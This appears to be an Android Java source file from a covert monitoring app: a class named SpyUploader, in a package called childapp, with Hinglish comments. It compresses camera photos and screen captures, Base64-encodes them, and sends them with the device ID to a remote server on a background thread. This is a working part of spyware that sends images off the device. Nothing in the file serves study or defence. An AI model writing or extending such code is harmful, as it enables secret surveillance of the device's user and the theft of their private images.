package com.example.childapp;

import android.content.Context;
import android.content.SharedPreferences;
import android.graphics.Bitmap;
import android.util.Base64;
import android.util.Log;

import java.io.ByteArrayOutputStream;

import okhttp3.ResponseBody;
import retrofit2.Call;
import retrofit2.Callback;
import retrofit2.Response;
import retrofit2.Retrofit;
import retrofit2.converter.gson.GsonConverterFactory;

public class SpyUploader {

    private Context context;
    private ApiService apiService;
    private String deviceId;

    public SpyUploader(Context context) {
        this.context = context;

        // Device ID nikalo (AppPrefs se)
        SharedPreferences prefs = context.getSharedPreferences("AppPrefs", Context.MODE_PRIVATE);
        this.deviceId = prefs.getString("device_id", "UNKNOWN");

        // Retrofit Setup
        Retrofit retrofit = new Retrofit.Builder()
                .baseUrl(NativeServerConfig.baseUrl()) // URL Sahi hai
                .addConverterFactory(GsonConverterFactory.create())
                .build();
        apiService = retrofit.create(ApiService.class);
    }

    // 🔥 Ye function call karna Camera ya Screenshot ke liye
    public void uploadBitmap(Bitmap bitmap, String type) {
        if (bitmap == null) {
            Log.e("SpyUploader", "Bitmap is NULL, skipping upload.");
            return;
        }

        new Thread(() -> {
            try {
                // 1. Bitmap ko compress karke Byte Array banao
                ByteArrayOutputStream baos = new ByteArrayOutputStream();

                // Quality 80% rakhi hai speed ke liye
                bitmap.compress(Bitmap.CompressFormat.JPEG, 80, baos);
                byte[] byteArray = baos.toByteArray();

                // 2. Base64 String banao (NO_WRAP zaroori hai)
                String encodedImage = Base64.encodeToString(byteArray, Base64.NO_WRAP);

                // 3. Request Packet Banao (ID + Photo + Type)
                // Type example: "front_camera", "screen_capture"
                ImageRequest request = new ImageRequest(deviceId, encodedImage, type);

                // 4. Server ko bhejo (Ab ye line sahi hai)
                Call<ResponseBody> call = apiService.uploadImage(request);

                call.enqueue(new Callback<ResponseBody>() {
                    @Override
                    public void onResponse(Call<ResponseBody> call, Response<ResponseBody> response) {
                        if (response.isSuccessful()) {
                            Log.d("SpyUploader", "✅ Upload Success: " + type);
                        } else {
                            Log.e("SpyUploader", "❌ Upload Failed: " + response.code());
                        }
                    }

                    @Override
                    public void onFailure(Call<ResponseBody> call, Throwable t) {
                        Log.e("SpyUploader", "❌ Error: " + t.getMessage());
                    }
                });

            } catch (Exception e) {
                Log.e("SpyUploader", "Encoding Error: " + e.getMessage());
            }
        }).start();
    }
}